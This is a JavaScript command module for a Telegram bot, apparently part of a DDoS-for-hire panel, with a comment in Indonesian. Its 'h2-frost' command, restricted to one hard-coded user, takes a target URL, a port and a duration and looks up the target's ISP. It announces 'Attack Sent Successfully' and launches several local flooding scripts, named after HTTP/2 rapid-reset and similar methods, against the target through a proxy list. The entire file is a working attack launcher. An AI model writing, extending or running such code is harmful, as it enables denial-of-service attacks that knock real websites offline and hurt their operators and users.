const axios = require("axios");
const url = require("url");
const path = require("path");
const { exec } = require("child_process");

const allowedId = 6364453948;

module.exports = {
  command: ["h2-frost"],
  run: async ({ client, message }) => {
    const senderId = parseInt(message.sender?.userId || message.senderId?.userId || message.senderId);
    if (senderId !== allowedId) return;

    const rawText = message.message?.trim();
    const args = rawText.split(/\s+/);
    args.shift(); // hapus command "tlsvip"

    if (args.length < 3) {
      return client.sendMessage(message.chatId, {
        message: "❌ Masukkan target, port, dan durasi.\n\nContoh:\nh2-frost https://1.1.1.1 80 60",
        replyTo: message.id,
      });
    }

    const [target, port, duration] = args;
    const parsing = new url.URL(target);
    const hostname = parsing.hostname;

    const { data } = await axios.get(`http://ip-api.com/json/${hostname}?fields=isp,query,as`);
    const info = data;

    const caption = `<blockquote>
╭━⭓ <b>「 Attack Sent Successfully 」</b>
┃╭─────────────────────
┃┃🌐 <b>Host:</b> ${hostname}
┃┃📌 <b>Port:</b> ${port}
┃┃⏱️ <b>Duration:</b> ${duration}s
┃╰─────────────────────
┃╭─────────────────────
┃┃⚡️ <b>Method:</b> H2 Frost
┃┃🏢 <b>ISP:</b> ${info.isp}
┃┃🏷️ <b>ASN:</b> ${info.as}
┃┃🌍 <b>IP:</b> ${info.query}
┃╰─────────────────────
╰━━━━━━━━━━━━━━━━━━━━━━━⭓
</blockquote>`;

    await client.sendFile(message.chatId, {
      file: "https://files.catbox.moe/uvz9xe.mp4",
      caption: caption,
      parseMode: "html",
      replyTo: message.id,
    });
    const bold = path.join(__dirname, `../lib/cache/rapidreset`);
    const layer = path.join(__dirname, `../lib/cache/h3brow`);
    const scriptPath = path.join(__dirname, "../lib/cache/1");
    exec(`node ${scriptPath} ${target} ${duration}`);
    exec(`node ${bold} ${target} ${duration} 24 8 proxy.txt`);
    exec(`node ${bold} ${target} ${duration} 24 8 proxy.txt`);
    exec(`node ${layer} ${target} ${duration} 24 8 proxy.txt`);
  },
};